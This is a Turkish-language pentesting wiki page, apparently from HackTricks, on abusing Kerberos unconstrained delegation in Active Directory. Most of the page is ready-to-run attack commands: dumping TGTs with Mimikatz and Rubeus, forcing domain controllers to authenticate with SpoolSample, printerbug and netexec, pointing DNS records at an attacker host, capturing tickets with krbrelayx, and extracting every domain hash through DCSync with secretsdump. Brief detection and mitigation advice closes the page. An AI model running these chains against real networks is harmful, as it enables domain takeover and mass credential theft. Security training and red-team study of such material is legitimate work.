# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Kısıtlanmamış Yetkilendirme

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Kısıtlanmamış yetkilendirme

Bu, bir Etki Alanı Yöneticisinin etki alanındaki herhangi bir **Bilgisayar** için ayarlayabileceği bir özelliktir. Ardından, bir **kullanıcı Bilgisayarda oturum açtığında** , bu kullanıcının **TGT'sinin bir kopyası** , DC tarafından sağlanan **TGS'nin içinde gönderilir** ve **LSASS belleğine kaydedilir**. Dolayısıyla, makinede Yönetici ayrıcalıklarınız varsa **biletleri dökebilir ve kullanıcıların kimliğine bürünebilirsiniz** .

Etki alanı yöneticisi, "Kısıtlanmamış Yetkilendirme" özelliği etkin olan bir Bilgisayarda oturum açarsa ve o makinede yerel yönetici ayrıcalıklarınız varsa bileti dökebilir ve Etki Alanı Yöneticisinin kimliğine her yerde bürünebilirsiniz (etki alanında ayrıcalık yükseltme).

[userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) özniteliğinin [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) içerip içermediğini denetleyerek bu özniteliğe sahip **Bilgisayar nesnelerini bulabilirsiniz** . Bunu, powerview'in kullandığı ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’ LDAP filtresiyle yapabilirsiniz:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Yöneticinin (veya kurban kullanıcının) biletini belleğe **Mimikatz** ya da **Rubeus ile** [**Bileti Geçir**](pass-the-ticket.md) kullanarak yükleyin.\
Daha fazla bilgi: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**ired.team'de kısıtlanmamış yetkilendirme hakkında daha fazla bilgi.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Kimlik Doğrulamaya Zorlama**

Bir saldırgan, **"Kısıtlanmamış Yetkilendirme" için izin verilen bir bilgisayarı ele geçirebilirse**, bir **Yazdırma sunucusunu** , sunucunun belleğine **bir TGT kaydederek** ona karşı **otomatik olarak oturum açmaya** **kandırabilir** \
Ardından saldırgan, yazdırma sunayısının bilgisayar hesabının kimliğine **bürünmek için Bileti Aktar saldırısı** gerçekleştirebilir.

Bir yazdırma sunucusunun herhangi bir makinede oturum açmasını sağlamak için [**SpoolSample**](https://github.com/leechristensen/SpoolSample) kullanabilirsiniz:

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

TGT bir etki alanı denetleyicisinden geliyorsa [**DCSync saldırısı**](acl-persistence-abuse/index.html#dcsync) gerçekleştirip DC'deki tüm karma değerleri elde edebilirsiniz.\
[**Bu saldırı hakkında ired.team'de daha fazla bilgi.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

**Kimlik doğrulamaya zorlamanın** diğer yollarını burada bulabilirsiniz:


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Kurbanın kısıtlanmamış yetkilendirme ana makinenizde **Kerberos** ile kimlik doğrulaması yapmasını sağlayan diğer tüm zorlama yöntemleri de işe yarar. Modern ortamlarda bu, genellikle klasik PrinterBug akışını, erişilebilir RPC arabirimine bağlı olarak **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** veya **WebClient/WebDAV** tabanlı zorlama yöntemleriyle değiştirmek anlamına gelir.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Kısıtlanmamış yetkilendirmeye sahip kullanıcı/hizmet hesabını kötüye kullanma

Kısıtlanmamış yetkilendirme **yalnızca bilgisayar nesneleriyle sınırlı değildir**. Bir **kullanıcı/hizmet hesabı** da `TRUSTED_FOR_DELEGATION` olarak yapılandırılabilir. Bu senaryoda pratik gereklilik, hesabın **sahibi olduğu bir SPN** için Kerberos hizmet biletleri almasıdır.

Bu, çok yaygın 2 saldırı yoluna yol açar:

1. Kısıtlanmamış temsilci atamasına sahip **kullanıcı hesabının** parolasını/hash'ini ele geçirir, ardından aynı hesaba **bir SPN eklersiniz** .
2. Hesapta zaten bir veya daha fazla SPN vardır, ancak bunlardan biri **eski/kullanımdan kaldırılmış bir ana bilgisayar adına** işaret eder; eksik **DNS A kaydını** yeniden oluşturmak, SPN kümesini değiştirmeden kimlik doğrulama akışını ele geçirmek için yeterlidir.<sup>[[8]](#references)</sup>

Linux'ta temel akış:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Bu, kısıtlanmamış temsilci ataması olan asıl hesap bir **hizmet hesabıysa** ve etki alanına katılmış bir ana bilgisayarda kod çalıştırma yetkiniz değil de yalnızca hesap kimlik bilgileri varsa özellikle kullanışlıdır.
- Hedef kullanıcının zaten **eski bir SPN'si** varsa, karşılık gelen **DNS kaydını** yeniden oluşturmak, AD'ye yeni bir SPN yazmaktan daha az dikkat çekici olabilir.
- Linux odaklı güncel saldırı yöntemlerinde `addspn.py`, `dnstool.py`, `krbrelayx.py` ve bir kimlik doğrulamaya zorlama yöntemi kullanılır; zinciri tamamlamak için bir Windows ana bilgisayarına dokunmanız gerekmez.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Saldırganın oluşturduğu bir bilgisayarla Kısıtlanmamış Temsilci Atamasını Kötüye Kullanma

Modern etki alanlarında çoğunlukla `MachineAccountQuota > 0` (varsayılan 10) bulunur; bu, kimliği doğrulanmış tüm asıl hesapların en fazla N bilgisayar nesnesi oluşturmasına olanak tanır. `SeEnableDelegationPrivilege` belirteci ayrıcalığına (veya eşdeğer haklara) da sahipseniz, yeni oluşturulan bilgisayarı kısıtlanmamış temsilci atamasına güvenecek şekilde ayarlayabilir ve ayrıcalıklı sistemlerden gelen TGT'leri toplayabilirsiniz.<sup>[[1]](#references)</sup>

Üst düzey akış:

1) Denetiminizde olan bir bilgisayar oluşturun

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Sahte ana bilgisayar adını etki alanı içinde çözümlenebilir hâle getirin

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Saldırganın denetimindeki bilgisayarda Kısıtlanmamış Temsilci Atamasını etkinleştirin

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

İşe yaramasının nedeni: Kısıtlanmamış temsilci atamasında, temsilci ataması etkinleştirilmiş bilgisayardaki LSA gelen TGT'leri önbelleğe alır. Bir DC'yi veya ayrıcalıklı sunucuyu sahte ana bilgisayarınıza kimlik doğrulaması yapmaya kandırırsanız, makinenin TGT'si saklanır ve dışa aktarılabilir.

4) Dışa aktarma modunda krbrelayx'i başlatın ve Kerberos materyalini hazırlayın

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) DC'yi/sunucuları sahte ana bilgisayarınıza kimlik doğrulaması yapmaya zorlayın

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

Bir makine kimlik doğrulaması yaptığında krbrelayx ccache dosyalarını kaydeder. Örneğin:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) DCSync işlemini gerçekleştirmek için ele geçirilen DC makine TGT'sini kullanın

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Notlar ve gereksinimler:

- `MachineAccountQuota > 0` ayrıcalıksız kullanıcıların bilgisayar oluşturmasını sağlar; aksi takdirde açıkça verilmiş haklara ihtiyacınız vardır.
- Bir bilgisayarda `TRUSTED_FOR_DELEGATION` ayarlamak için `SeEnableDelegationPrivilege` (veya etki alanı yöneticisi yetkisi) gerekir.
- DC'nin FQDN ile erişebilmesi için sahte ana bilgisayarınıza ad çözümlemesi (DNS A kaydı) sağlandığından emin olun.
- Kimlik doğrulamaya zorlama için kullanılabilir bir yöntem gerekir (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN vb.). Mümkünse bunları DC'lerde devre dışı bırakın.
- Kurban hesabı **"Hesap hassastır ve devredilemez"** olarak işaretlenmişse veya **Protected Users** grubunun üyesiyse, iletilen TGT hizmet biletine eklenmez; dolayısıyla bu zincir yeniden kullanılabilir bir TGT sağlamaz.<sup>[[9]](#references)</sup>
- Kimlik doğrulayan istemci/sunucuda **Credential Guard** etkinse Windows, **Kerberos kısıtlanmamış yetkilendirmeyi** engeller; bu da operatör açısından geçerli olabilecek zorlama yollarının başarısız olmasına neden olabilir.

Algılama ve güvenliği güçlendirme önerileri:

- UAC `TRUSTED_FOR_DELEGATION` ayarlandığında, Olay Kimliği 4741 (bilgisayar hesabı oluşturuldu) ve 4742/4738 (bilgisayar/kullanıcı hesabı değiştirildi) için uyarı oluşturun.
- Etki alanı bölgesine olağandışı DNS A kaydı eklenip eklenmediğini izleyin.
- Beklenmeyen ana makinelerden gelen 4768/4769 olaylarındaki artışları ve DC olmayan ana makinelere yapılan DC kimlik doğrulamalarını izleyin.
- `SeEnableDelegationPrivilege` ayrıcalığını mümkün olduğunca az sayıda hesaba verin, uygulanabilir olduğunda `MachineAccountQuota=0` ayarını yapın ve DC'lerde Print Spooler'ı devre dışı bırakın. LDAP imzalamayı ve kanal bağlamayı zorunlu kılın.

### <span class="translation-source-anchor" id="mitigation"></span>Azaltma

- DA/Admin oturum açmalarını belirli hizmetlerle sınırlayın
- Ayrıcalıklı hesaplar için "Hesap hassastır ve devredilemez" ayarını yapın.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [HTB: Delegate — SYSVOL kimlik bilgileri → Hedefli Kerberoast → Kısıtlanmamış Yetkilendirme → DA için DCSync](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – Kısıtlanmamış yetkilendirme yoluyla etki alanının ele geçirilmesi](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (CME çatalı)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Active Directory'de Kısıtlanmamış Yetkilendirme](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Protected Users güvenlik grubu](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – DC yazdırma sunucusu ve Kerberos yetkilendirmesi yoluyla etki alanının ele geçirilmesi](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
